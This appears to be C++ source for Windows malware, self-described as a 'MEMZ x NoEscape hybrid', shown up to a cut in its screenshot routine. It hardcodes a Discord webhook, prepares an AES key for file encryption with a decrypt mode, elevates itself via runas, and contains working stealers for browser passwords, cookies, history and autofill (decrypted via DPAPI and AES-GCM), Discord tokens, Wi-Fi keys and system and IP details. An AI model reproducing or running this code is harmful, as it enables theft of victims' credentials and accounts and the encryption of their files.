// ============================================================
//  GETFUCKED - MEMZ x NoEscape hybrid
// ============================================================
#define UNICODE
#define _UNICODE
#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0A00
#define WINVER 0x0A00
#define NTDDI_VERSION 0x0A000000
#define _CRT_SECURE_NO_WARNINGS

#include <windows.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <winhttp.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <shellapi.h>
#include <lm.h>
#include <wlanapi.h>
#include <userenv.h>
#include <mmsystem.h>
#include <objbase.h>
#include <string>
#include <vector>
#include <map>
#include <set>
#include <fstream>
#include <sstream>
#include <thread>
#include <atomic>
#include <mutex>
#include <algorithm>
#include <cstdarg>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cctype>
#include <cwchar>
#include <ctime>

#pragma comment(lib,"bcrypt.lib")
#pragma comment(lib,"crypt32.lib")
#pragma comment(lib,"winhttp.lib")
#pragma comment(lib,"netapi32.lib")
#pragma comment(lib,"shlwapi.lib")
#pragma comment(lib,"wlanapi.lib")
#pragma comment(lib,"userenv.lib")
#pragma comment(lib,"winmm.lib")
#pragma comment(lib,"ole32.lib")
#pragma comment(lib,"gdi32.lib")
#pragma comment(lib,"user32.lib")
#pragma comment(lib,"advapi32.lib")
#pragma comment(lib,"shell32.lib")

static const wchar_t* WEBHOOK_HOST_H = L"discord.com";
static const wchar_t* WEBHOOK_PATH_H = L"/api/webhooks/1581315147379515394/cq_aE8xmRuFOB3sf7VfSEuKyKuPflyLkFXxXx6Csder-vVtIkNpoE59NhA2UnkAVZiYP";

// ------------------------------------------------------------
// globals
// ------------------------------------------------------------
static const ULONGLONG MIN_MELT = 22000;
static const ULONGLONG MAX_MELT = 90000;
static const int       USERCOUNT = 100;

static std::atomic<bool> g_encDone(false);
static std::atomic<int>  g_encCount(0);
static std::atomic<int>  g_created(0);
static std::atomic<int>  g_failed(0);
static std::mutex        g_logMx;
static std::wstring      g_root;
static std::wstring      g_docs;
static std::wstring      g_bootLog;
static BYTE              g_key[32];
static std::string       g_token;
static ULONGLONG         g_start = 0;

// ------------------------------------------------------------
// forward decls
// ------------------------------------------------------------
static bool ReadAllW(const std::wstring& p, std::vector<BYTE>& out);
static bool WriteAllW(const std::wstring& p, const void* d, size_t n);
static bool IsElevated();

// ------------------------------------------------------------
// small utils
// ------------------------------------------------------------
static std::string W2A(const std::wstring& w) {
    if (w.empty()) return std::string();
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), NULL, 0, NULL, NULL);
    std::string s(n, 0);
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], n, NULL, NULL);
    return s;
}
static std::wstring A2W(const std::string& a) {
    if (a.empty()) return std::wstring();
    int n = MultiByteToWideChar(CP_UTF8, 0, a.c_str(), (int)a.size(), NULL, 0);
    std::wstring s(n, 0);
    MultiByteToWideChar(CP_UTF8, 0, a.c_str(), (int)a.size(), &s[0], n);
    return s;
}
static std::string Now() {
    SYSTEMTIME st; GetLocalTime(&st);
    char b[32];
    sprintf(b, "%02d:%02d:%02d", st.wHour, st.wMinute, st.wSecond);
    return std::string(b);
}
static std::string Hex(const BYTE* d, size_t n) {
    static const char* t = "0123456789abcdef";
    std::string s; s.resize(n * 2);
    for (size_t i = 0; i < n; i++) { s[i * 2] = t[d[i] >> 4]; s[i * 2 + 1] = t[d[i] & 15]; }
    return s;
}
static bool FromHex(const std::string& h, std::vector<BYTE>& out) {
    if (h.size() % 2) return false;
    out.clear();
    for (size_t i = 0; i < h.size(); i += 2) {
        auto v = [](char c) -> int {
            if (c >= '0' && c <= '9') return c - '0';
            if (c >= 'a' && c <= 'f') return c - 'a' + 10;
            if (c >= 'A' && c <= 'F') return c - 'A' + 10;
            return -1;
        };
        int a = v(h[i]), b = v(h[i + 1]);
        if (a < 0 || b < 0) return false;
        out.push_back((BYTE)((a << 4) | b));
    }
    return true;
}

// ------------------------------------------------------------
// logging
// ------------------------------------------------------------
static void Log(const char* fmt, ...) {
    char body[2048];
    va_list ap; va_start(ap, fmt);
    vsnprintf(body, sizeof(body), fmt, ap);
    va_end(ap);

    std::lock_guard<std::mutex> lk(g_logMx);
    std::string line = Now() + " " + body + "\r\n";
    OutputDebugStringA(line.c_str());

    if (!g_root.empty()) {
        HANDLE h = CreateFileW((g_root + L"\\log.txt").c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
                               NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (h != INVALID_HANDLE_VALUE) {
            SetFilePointer(h, 0, NULL, FILE_END);
            DWORD w = 0;
            WriteFile(h, line.data(), (DWORD)line.size(), &w, NULL);
            CloseHandle(h);
        }
    }
    if (!g_bootLog.empty()) {
        HANDLE b = CreateFileW(g_bootLog.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
                               NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (b != INVALID_HANDLE_VALUE) {
            SetFilePointer(b, 0, NULL, FILE_END);
            DWORD w = 0;
            WriteFile(b, line.data(), (DWORD)line.size(), &w, NULL);
            CloseHandle(b);
        }
    }
}

// ------------------------------------------------------------
// file io
// ------------------------------------------------------------
static bool ReadAllW(const std::wstring& p, std::vector<BYTE>& out) {
    HANDLE h = CreateFileW(p.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart > 64 * 1024 * 1024) { CloseHandle(h); return false; }
    out.resize((size_t)sz.QuadPart);
    DWORD got = 0;
    if (!out.empty() && !ReadFile(h, out.data(), (DWORD)out.size(), &got, NULL)) { CloseHandle(h); return false; }
    out.resize(got);
    CloseHandle(h);
    return true;
}
static bool WriteAllW(const std::wstring& p, const void* d, size_t n) {
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD w = 0;
    BOOL ok = WriteFile(h, d, (DWORD)n, &w, NULL);
    CloseHandle(h);
    return ok != FALSE;
}
static bool WriteAllA(const std::wstring& p, const std::string& s) {
    return WriteAllW(p, s.data(), s.size());
}
static void MkDir(const std::wstring& p) { CreateDirectoryW(p.c_str(), NULL); }

// ------------------------------------------------------------
// paths
// ------------------------------------------------------------
static std::wstring Known(int csidl) {
    wchar_t b[MAX_PATH] = { 0 };
    SHGetFolderPathW(NULL, csidl | CSIDL_FLAG_CREATE, NULL, SHGFP_TYPE_CURRENT, b);
    return std::wstring(b);
}
static std::wstring LocalApp() { return Known(CSIDL_LOCAL_APPDATA); }
static std::wstring RoamApp()  { return Known(CSIDL_APPDATA); }
static std::wstring TempDir()  { wchar_t b[MAX_PATH]; GetTempPathW(MAX_PATH, b); return std::wstring(b); }
static std::wstring ExeDir() {
    wchar_t b[MAX_PATH] = { 0 };
    GetModuleFileNameW(NULL, b, MAX_PATH);
    wchar_t* s = wcsrchr(b, L'\\');
    if (s) *s = 0;
    return std::wstring(b);
}
static bool IsDecryptMode() {
    wchar_t b[MAX_PATH] = { 0 };
    GetModuleFileNameW(NULL, b, MAX_PATH);
    std::wstring low = b;
    for (size_t i = 0; i < low.size(); i++) {
        wchar_t c = low[i];
        if (c >= L'A' && c <= L'Z') low[i] = (wchar_t)(c + 32);
    }
    if (low.find(L"decrypt") != std::wstring::npos) return true;
    int argc = 0;
    LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);
    bool d = false;
    if (argv) {
        for (int i = 1; i < argc; i++) if (wcscmp(argv[i], L"/d") == 0) d = true;
        LocalFree(argv);
    }
    return d;
}

// ------------------------------------------------------------
// elevation
// ------------------------------------------------------------
static bool IsElevated() {
    HANDLE t = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t)) return false;
    TOKEN_ELEVATION te{}; DWORD cb = 0;
    bool r = false;
    if (GetTokenInformation(t, TokenElevation, &te, sizeof(te), &cb)) r = te.TokenIsElevated != 0;
    CloseHandle(t);
    return r;
}
static bool RelaunchElevated() {
    wchar_t self[MAX_PATH] = { 0 };
    GetModuleFileNameW(NULL, self, MAX_PATH);
    SHELLEXECUTEINFOW si{};
    si.cbSize = sizeof(si);
    si.fMask = SEE_MASK_NOCLOSEPROCESS;
    si.lpVerb = L"runas";
    si.lpFile = self;
    si.lpParameters = L"/e";
    si.nShow = SW_SHOWNORMAL;
    if (!ShellExecuteExW(&si)) {
        Log("relaunch FAIL %lu", GetLastError());
        return false;
    }
    if (si.hProcess) CloseHandle(si.hProcess);
    Log("relaunched elevated");
    return true;
}

// ------------------------------------------------------------
// crypto helpers
// ------------------------------------------------------------
static void Sha256(const void* d, size_t n, BYTE out[32]) {
    BCRYPT_ALG_HANDLE a = NULL;
    BCRYPT_HASH_HANDLE h = NULL;
    DWORD cb = 0, hl = 0;
    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_SHA256_ALGORITHM, NULL, 0) == 0) {
        BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&hl, sizeof(hl), &cb, 0);
        std::vector<BYTE> obj(hl);
        if (BCryptCreateHash(a, &h, obj.data(), hl, NULL, 0, 0) == 0) {
            BCryptHashData(h, (PUCHAR)d, (ULONG)n, 0);
            BCryptFinishHash(h, out, 32, 0);
            BCryptDestroyHash(h);
        }
        BCryptCloseAlgorithmProvider(a, 0);
    }
}
static void GenKey() {
    BCryptGenRandom(NULL, g_key, 32, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    BYTE h[32]; Sha256(g_key, 32, h);
    g_token = Hex(h, 8);
}
static bool AesCbc(bool enc, const BYTE* iv, const BYTE* in, size_t n, std::vector<BYTE>& out) {
    BCRYPT_ALG_HANDLE a = NULL;
    BCRYPT_KEY_HANDLE k = NULL;
    DWORD cb = 0, ol = 0, kl = 0, bl = 0;
    bool ok = false;
    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_AES_ALGORITHM, NULL, 0) != 0) return false;
    BCryptSetProperty(a, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                      sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&ol, sizeof(ol), &cb, 0);
    BCryptGetProperty(a, BCRYPT_KEY_LENGTH, (PUCHAR)&kl, sizeof(kl), &cb, 0);
    BCryptGetProperty(a, BCRYPT_BLOCK_LENGTH, (PUCHAR)&bl, sizeof(bl), &cb, 0);
    std::vector<BYTE> obj(ol);
    if (BCryptGenerateSymmetricKey(a, &k, obj.data(), ol, g_key, kl, 0) == 0) {
        std::vector<BYTE> ivc(iv, iv + bl);
        out.resize(n + bl + 16);
        ULONG res = 0;
        if (enc) {
            if (BCryptEncrypt(k, (PUCHAR)in, (ULONG)n, NULL, ivc.data(), bl, out.data(),
                              (ULONG)out.size(), &res, 0) == 0) { out.resize(res); ok = true; }
        } else {
            if (BCryptDecrypt(k, (PUCHAR)in, (ULONG)n, NULL, ivc.data(), bl, out.data(),
                              (ULONG)out.size(), &res, 0) == 0) { out.resize(res); ok = true; }
        }
        BCryptDestroyKey(k);
    }
    BCryptCloseAlgorithmProvider(a, 0);
    return ok;
}
static bool AesGcm(const BYTE* key, size_t keyLen, const BYTE* blob, size_t n, std::string& out) {
    if (n < 31) return false;
    const BYTE* nonce = blob + 3;
    size_t ctLen = n - 3 - 12 - 16;
    const BYTE* ct = blob + 15;
    const BYTE* tag = blob + 15 + ctLen;

    BCRYPT_ALG_HANDLE a = NULL; BCRYPT_KEY_HANDLE k = NULL;
    DWORD cb = 0, ol = 0; bool ok = false;
    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_AES_ALGORITHM, NULL, 0) != 0) return false;
    BCryptSetProperty(a, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&ol, sizeof(ol), &cb, 0);
    std::vector<BYTE> obj(ol);
    if (BCryptGenerateSymmetricKey(a, &k, obj.data(), ol, (PUCHAR)key, (ULONG)keyLen, 0) == 0) {
        BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
        BCRYPT_INIT_AUTH_MODE_INFO(info);
        info.pbNonce = (PUCHAR)nonce;
        info.cbNonce = 12;
        info.pbTag = (PUCHAR)tag;
        info.cbTag = 16;
        out.resize(ctLen);
        ULONG res = 0;
        if (BCryptDecrypt(k, (PUCHAR)ct, (ULONG)ctLen, &info, NULL, 0,
                          (PUCHAR)out.data(), (ULONG)out.size(), &res, 0) == 0) {
            out.resize(res); ok = true;
        }
        BCryptDestroyKey(k);
    }
    BCryptCloseAlgorithmProvider(a, 0);
    return ok;
}
static bool Dpapi(const std::vector<BYTE>& in, std::vector<BYTE>& out) {
    DATA_BLOB d{}, b{};
    d.pbData = (BYTE*)in.data();
    d.cbData = (DWORD)in.size();
    if (!CryptUnprotectData(&d, NULL, NULL, NULL, NULL, 0, &b)) return false;
    out.assign(b.pbData, b.pbData + b.cbData);
    LocalFree(b.pbData);
    return true;
}
static std::vector<BYTE> B64(const std::string& s) {
    std::vector<BYTE> out;
    DWORD n = 0;
    if (!CryptStringToBinaryA(s.c_str(), (DWORD)s.size(), CRYPT_STRING_BASE64, NULL, &n, NULL, NULL)) return out;
    out.resize(n);
    CryptStringToBinaryA(s.c_str(), (DWORD)s.size(), CRYPT_STRING_BASE64, out.data(), &n, NULL, NULL);
    out.resize(n);
    return out;
}

// ------------------------------------------------------------
// mini sqlite reader
// ------------------------------------------------------------
struct Db {
    std::vector<BYTE> d;
    size_t ps = 4096;
};
static bool RdVar(const BYTE* p, size_t max, size_t& used, unsigned long long& out) {
    out = 0; used = 0;
    for (int i = 0; i < 9 && used < max; i++) {
        BYTE b = p[used++];
        if (i == 8) { out = (out << 8) | b; return true; }
        out = (out << 7) | (b & 0x7F);
        if (!(b & 0x80)) return true;
    }
    return false;
}
static void ParseRec(const BYTE* p, size_t len, std::vector<std::string>& row) {
    size_t used = 0; unsigned long long hsz = 0;
    if (!RdVar(p, len, used, hsz)) return;
    if (hsz > len) return;
    std::vector<unsigned long long> types;
    size_t c = used;
    while (c < hsz) {
        unsigned long long t = 0; size_t u = 0;
        if (!RdVar(p + c, hsz - c, u, t)) return;
        types.push_back(t);
        c += u;
    }
    size_t off = (size_t)hsz;
    for (size_t ti = 0; ti < types.size(); ti++) {
        unsigned long long t = types[ti];
        if (off > len) return;
        if (t == 0) row.push_back("");
        else if (t >= 1 && t <= 6) {
            long long v = 0;
            for (int i = 0; i < (int)t && off < len; i++) v = (v << 8) | p[off++];
            row.push_back(std::to_string(v));
        }
        else if (t == 7) {
            if (off + 8 > len) return;
            double dv; memcpy(&dv, p + off, 8); off += 8;
            char b[64]; sprintf(b, "%g", dv); row.push_back(b);
        }
        else if (t == 8) row.push_back("0");
        else if (t == 9) row.push_back("1");
        else {
            size_t n = (size_t)((t - 12) / 2);
            if (off + n > len) return;
            row.push_back(std::string((const char*)p + off, n));
            off += n;
        }
    }
}
static void WalkTree(Db& db, int pno, std::vector<std::vector<std::string>>& rows) {
    if (pno < 1) return;
    size_t base = (size_t)(pno - 1) * db.ps;
    if (base + db.ps > db.d.size()) return;
    const BYTE* pg = &db.d[base];
    BYTE type = pg[0];
    if (type == 0x0D) {
        int nc = (pg[3] << 8) | pg[4];
        size_t off = 8;
        for (int i = 0; i < nc && off < db.ps; i++) {
            unsigned long long psz = 0, rid = 0; size_t u1 = 0, u2 = 0;
            if (!RdVar(pg + off, db.ps - off, u1, psz)) break;
            off += u1;
            if (!RdVar(pg + off, db.ps - off, u2, rid)) break;
            off += u2;
            size_t pl = (size_t)psz;
            if (off + pl > db.ps) pl = db.ps - off;
            std::vector<std::string> row;
            ParseRec(pg + off, pl, row);
            if (!row.empty()) rows.push_back(row);
            off += (size_t)psz;
        }
    } else if (type == 0x05) {
        int nc = (pg[3] << 8) | pg[4];
        size_t off = 12;
        for (int i = 0; i < nc && off + 2 <= db.ps; i++) {
            int child = (pg[off] << 8) | pg[off + 1];
            off += 2;
            WalkTree(db, child, rows);
        }
    }
}
static bool Query(const std::wstring& path, const char* table, std::vector<std::vector<std::string>>& out) {
    std::wstring tmp = TempDir() + L"q_" + std::to_wstring(GetTickCount64()) + L".db";
    if (!CopyFileW(path.c_str(), tmp.c_str(), FALSE)) return false;
    std::vector<BYTE> raw;
    bool ok = ReadAllW(tmp, raw);
    DeleteFileW(tmp.c_str());
    if (!ok || raw.size() < 200) return false;

    Db db;
    db.d.swap(raw);
    int ps = (db.d[16] << 8) | db.d[17];
    if (ps < 512 || ps > 65536) ps = 4096;
    db.ps = (size_t)ps;

    std::vector<std::vector<std::string>> master;
    WalkTree(db, 1, master);
    int root = 0;
    for (size_t i = 0; i < master.size(); i++) {
        if (master[i].size() >= 4 && master[i][0] == "table" && master[i][1] == table) {
            root = atoi(master[i][3].c_str());
            break;
        }
    }
    if (!root) return false;
    WalkTree(db, root, out);
    return !out.empty();
}

// ------------------------------------------------------------
// chrome-family
// ------------------------------------------------------------
struct Brand { const wchar_t* name; std::wstring base; };
static std::vector<Brand> Brands() {
    std::vector<Brand> v;
    std::wstring la = LocalApp(), ra = RoamApp();
    Brand a; a.name = L"google"; a.base = la + L"\\Google\\Chrome\\User Data"; v.push_back(a);
    Brand b; b.name = L"edge";   b.base = la + L"\\Microsoft\\Edge\\User Data"; v.push_back(b);
    Brand c; c.name = L"brave";  c.base = la + L"\\BraveSoftware\\Brave-Browser\\User Data"; v.push_back(c);
    Brand d; d.name = L"opera";  d.base = ra + L"\\Opera Software\\Opera Stable"; v.push_back(d);
    Brand e; e.name = L"operagx";e.base = ra + L"\\Opera Software\\Opera GX Stable"; v.push_back(e);
    return v;
}
static bool GetMasterKey(const std::wstring& base, std::vector<BYTE>& key) {
    std::vector<BYTE> raw;
    if (!ReadAllW(base + L"\\Local State", raw)) return false;
    std::string js(raw.begin(), raw.end());
    size_t p = js.find("\"encrypted_key\"");
    if (p == std::string::npos) return false;
    p = js.find(':', p);
    size_t q1 = js.find('"', p), q2 = js.find('"', q1 + 1);
    if (q1 == std::string::npos || q2 == std::string::npos) return false;
    std::vector<BYTE> blob = B64(js.substr(q1 + 1, q2 - q1 - 1));
    if (blob.size() < 6) return false;
    std::vector<BYTE> enc(blob.begin() + 5, blob.end());
    return Dpapi(enc, key) && key.size() == 32;
}
static std::string DecValue(const std::vector<BYTE>& key, const std::string& v) {
    if (v.size() < 4) return "";
    std::string pre = v.substr(0, 3);
    if (pre != "v10" && pre != "v11") return v;
    std::string out;
    if (AesGcm(key.data(), key.size(), (const BYTE*)v.data(), v.size(), out)) return out;
    return "";
}

static void GrabChrome() {
    std::string hist, fill, pass, cook, rbCook;
    std::set<std::string> seenH, seenP;

    std::vector<Brand> bs = Brands();
    for (size_t bi = 0; bi < bs.size(); bi++) {
        Brand& b = bs[bi];
        if (GetFileAttributesW(b.base.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        std::vector<BYTE> key;
        bool haveKey = GetMasterKey(b.base, key);

        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW((b.base + L"\\*").c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) continue;
        std::vector<std::wstring> profs;
        do {
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
            std::wstring n = fd.cFileName;
            if (n == L"." || n == L"..") continue;
            if (n == L"Default" || n.rfind(L"Profile", 0) == 0)
                profs.push_back(b.base + L"\\" + n);
        } while (FindNextFileW(h, &fd));
        FindClose(h);

        std::string bn = W2A(b.name);

        for (size_t pi = 0; pi < profs.size(); pi++) {
            std::wstring prof = profs[pi];
            std::vector<std::vector<std::string>> rows;

            if (Query(prof + L"\\History", "urls", rows)) {
                int cnt = 0;
                for (size_t i = 0; i < rows.size(); i++) {
                    if (rows[i].size() < 3 || rows[i][1].empty()) continue;
                    if (rows[i][1].rfind("http", 0) != 0) continue;
                    std::string u = rows[i][1];
                    if (u.size() > 300) u = u.substr(0, 300);
                    if (!seenH.insert(u).second) continue;
                    long long t = atoll(rows[i][2].c_str()) / 1000000 - 11644473600LL;
                    time_t tt = (time_t)t;
                    struct tm tmv;
                    gmtime_s(&tmv, &tt);
                    char ds[32];
                    strftime(ds, sizeof(ds), "%Y-%m-%d %H:%M", &tmv);
                    hist += "[+] " + u + " (" + ds + ")\r\n";
                    if (++cnt >= 400) break;
                }
                Log("%s HIST: %d", bn.c_str(), cnt);
            }
            rows.clear();
            if (Query(prof + L"\\Login Data", "logins", rows)) {
                int cnt = 0;
                for (size_t i = 0; i < rows.size(); i++) {
                    if (rows[i].size() < 5) continue;
                    std::string url = rows[i][0], user = rows[i][3], pw;
                    if (haveKey) pw = DecValue(key, rows[i][4]);
                    if (pw.empty()) pw = "<v20>";
                    if (seenP.insert(url + user).second) {
                        pass += "[+] " + url + " (" + user + ") : " + pw + "\r\n";
                        cnt++;
                    }
                }
                Log("%s PASS: %d", bn.c_str(), cnt);
            }
            rows.clear();
            if (Query(prof + L"\\Web Data", "autofill", rows)) {
                int cnt = 0;
                for (size_t i = 0; i < rows.size(); i++) {
                    if (rows[i].size() < 3) continue;
                    if (rows[i][1].empty() || rows[i][2].empty()) continue;
                    std::string v = rows[i][2];
                    if (v.size() > 120) v = v.substr(0, 120);
                    fill += "[+] " + rows[i][1] + " = " + v + "\r\n";
                    if (++cnt >= 300) break;
                }
                Log("%s FILL: %d", bn.c_str(), cnt);
            }
            rows.clear();
            if (Query(prof + L"\\Network\\Cookies", "cookies", rows)) {
                int cnt = 0;
                for (size_t i = 0; i < rows.size(); i++) {
                    if (rows[i].size() < 7 || !haveKey) continue;
                    std::string host = rows[i][1], name = rows[i][2];
                    std::string dec = DecValue(key, rows[i][6]);
                    if (dec.empty()) continue;
                    if (host.find("roblox") != std::string::npos)
                        rbCook += host + "\t" + name + "=" + dec + "\r\n";
                    if (host.find("discord") != std::string::npos)
                        cook += host + "\t" + name + "=" + dec + "\r\n";
                    cnt++;
                }
                Log("%s COOK: %d", bn.c_str(), cnt);
            } else Log("%s COOK unreadable", bn.c_str());
        }
    }
    WriteAllA(g_root + L"\\history.txt", hist.empty() ? std::string("no history\r\n") : hist);
    WriteAllA(g_root + L"\\passwords.txt", pass.empty() ? std::string("no passwords\r\n") : pass);
    WriteAllA(g_root + L"\\autofill.txt", fill.empty() ? std::string("no autofill\r\n") : fill);
    WriteAllA(g_root + L"\\roblox cookies.txt", rbCook.empty() ? std::string("no roblox cookies\r\n") : rbCook);
    WriteAllA(g_root + L"\\discord cookies.txt", cook);
}

// ------------------------------------------------------------
// firefox
// ------------------------------------------------------------
static void GrabFirefox() {
    std::wstring base = RoamApp() + L"\\Mozilla\\Firefox\\Profiles";
    WIN32_FIND_DATAW fd;
    HANDLE h = FindFirstFileW((base + L"\\*").c_str(), &fd);
    if (h == INVALID_HANDLE_VALUE) { Log("firefox: no profiles"); return; }
    std::string out;
    int n = 0;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        std::wstring prof = base + L"\\" + fd.cFileName;
        std::vector<BYTE> raw;
        if (!ReadAllW(prof + L"\\logins.json", raw)) continue;
        std::string js(raw.begin(), raw.end());
        size_t p = 0;
        while ((p = js.find("\"hostname\"", p)) != std::string::npos) {
            size_t h1 = js.find('"', p + 10);
            size_t h2 = (h1 == std::string::npos) ? h1 : js.find('"', h1 + 1);
            size_t u1 = js.find("\"username\"", p);
            size_t u2 = (u1 == std::string::npos) ? u1 : js.find('"', u1 + 10);
            size_t u3 = (u2 == std::string::npos) ? u2 : js.find('"', u2 + 1);
            if (h2 != std::string::npos && u3 != std::string::npos) {
                out += "[+] " + js.substr(h1 + 1, h2 - h1 - 1) + " (" +
                       js.substr(u2 + 1, u3 - u2 - 1) + ") : <encrypted>\r\n";
                n++;
            }
            p = (h2 == std::string::npos) ? p + 10 : h2;
        }
    } while (FindNextFileW(h, &fd));
    FindClose(h);
    if (!out.empty()) WriteAllA(g_root + L"\\firefox logins.txt", out);
    Log("firefox logins: %d", n);
}

// ------------------------------------------------------------
// discord / wifi / system
// ------------------------------------------------------------
static void GrabDiscord() {
    std::set<std::string> toks;
    std::vector<std::wstring> dirs;
    dirs.push_back(RoamApp() + L"\\discord\\Local Storage\\leveldb");
    dirs.push_back(RoamApp() + L"\\discordcanary\\Local Storage\\leveldb");
    dirs.push_back(RoamApp() + L"\\discordptb\\Local Storage\\leveldb");
    for (size_t di = 0; di < dirs.size(); di++) {
        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW((dirs[di] + L"\\*").c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) continue;
        do {
            std::wstring n = fd.cFileName;
            if (n.size() < 4) continue;
            std::wstring ext = n.substr(n.size() - 4);
            if (ext != L".ldb" && ext != L".log") continue;
            std::vector<BYTE> raw;
            if (!ReadAllW(dirs[di] + L"\\" + n, raw)) continue;
            std::string s(raw.begin(), raw.end());
            for (size_t i = 0; i + 30 < s.size(); i++) {
                if (!isalnum((unsigned char)s[i])) continue;
                size_t j = i;
                while (j < s.size() && (isalnum((unsigned char)s[j]) || s[j] == '.' ||
                                        s[j] == '_' || s[j] == '-')) j++;
                std::string c = s.substr(i, j - i);
                if (c.size() < 50 || c.size() > 90) { i = j; continue; }
                int dots = (int)std::count(c.begin(), c.end(), '.');
                if (dots == 2) toks.insert(c);
                i = j;
            }
        } while (FindNextFileW(h, &fd));
        FindClose(h);
    }
    std::string out;
    for (std::set<std::string>::iterator it = toks.begin(); it != toks.end(); ++it) out += *it + "\r\n";
    WriteAllA(g_root + L"\\discord token.txt", out.empty() ? std::string("no tokens\r\n") : out);
    Log("discord: %d", (int)toks.size());
}
static void GrabWifi() {
    std::string out;
    HANDLE h = NULL;
    DWORD ver = 0;
    if (WlanOpenHandle(2, NULL, &ver, &h) == ERROR_SUCCESS) {
        PWLAN_INTERFACE_INFO_LIST il = NULL;
        if (WlanEnumInterfaces(h, NULL, &il) == ERROR_SUCCESS) {
            for (DWORD i = 0; i < il->dwNumberOfItems; i++) {
                PWLAN_PROFILE_INFO_LIST pl = NULL;
                if (WlanGetProfileList(h, &il->InterfaceInfo[i].InterfaceGuid, NULL, &pl) != ERROR_SUCCESS) continue;
                for (DWORD k = 0; k < pl->dwNumberOfItems; k++) {
                    LPWSTR xml = NULL;
                    DWORD flags = 4;
                    if (WlanGetProfile(h, &il->InterfaceInfo[i].InterfaceGuid,
                                       pl->ProfileInfo[k].strProfileName, NULL, &xml, &flags, NULL) == ERROR_SUCCESS) {
                        std::wstring x = xml;
                        size_t p = x.find(L"<keyMaterial>");
                        std::string pw;
                        if (p != std::wstring::npos) {
                            size_t e = x.find(L"</keyMaterial>", p);
                            if (e != std::wstring::npos)
                                pw = W2A(x.substr(p + 13, e - p - 13));
                        }
                        out += W2A(pl->ProfileInfo[k].strProfileName) + " : " + pw + "\r\n";
                        WlanFreeMemory(xml);
                    }
                }
                WlanFreeMemory(pl);
            }
            WlanFreeMemory(il);
        }
        WlanCloseHandle(h, NULL);
    }
    WriteAllA(g_root + L"\\wifi.txt", out);
    Log("wifi: %d", (int)std::count(out.begin(), out.end(), '\n'));
}
static void GrabSystem() {
    std::string s;
    wchar_t buf[512];
    DWORD n = 512;
    if (GetComputerNameW(buf, &n)) s += "host=" + W2A(buf) + "\r\n";
    n = 512;
    if (GetUserNameW(buf, &n)) s += "user=" + W2A(buf) + "\r\n";
    s += "os=";
    HKEY k;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
                      0, KEY_READ, &k) == ERROR_SUCCESS) {
        wchar_t v[256]; DWORD sz = sizeof(v), t = 0;
        if (RegQueryValueExW(k, L"ProductName", NULL, &t, (LPBYTE)v, &sz) == ERROR_SUCCESS)
            s += W2A(v) + " ";
        sz = sizeof(v);
        if (RegQueryValueExW(k, L"DisplayVersion", NULL, &t, (LPBYTE)v, &sz) == ERROR_SUCCESS)
            s += W2A(v);
        RegCloseKey(k);
    }
    s += "\r\n";

    std::wstring ipf = TempDir() + L"ip.txt";
    DeleteFileW(ipf.c_str());
    std::wstring cmd = L"cmd /c curl -s https://api.ipify.org > \"" + ipf + L"\" 2>nul";
    STARTUPINFOW si{}; PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);
    std::wstring cc = cmd;
    if (CreateProcessW(NULL, &cc[0], NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 8000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
    std::vector<BYTE> ip;
    if (ReadAllW(ipf, ip)) s += "ip=" + std::string(ip.begin(), ip.end()) + "\r\n";
    WriteAllA(g_root + L"\\system.txt", s);
}

// ------------------------------------------------------------
// screenshot
// ------------------------------------------------------------
static void Shot() {
    int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
    HDC s = GetDC(NULL), m = CreateCompatibleDC(s);
    HBITMAP b = CreateCompatibleBitmap(s, w, h);
    SelectObject(m, b);
    BitBlt(m, 0, 0, w, h, s, 0, 0, SRCCOPY);

    BITMAPFILEHEADER fh{};
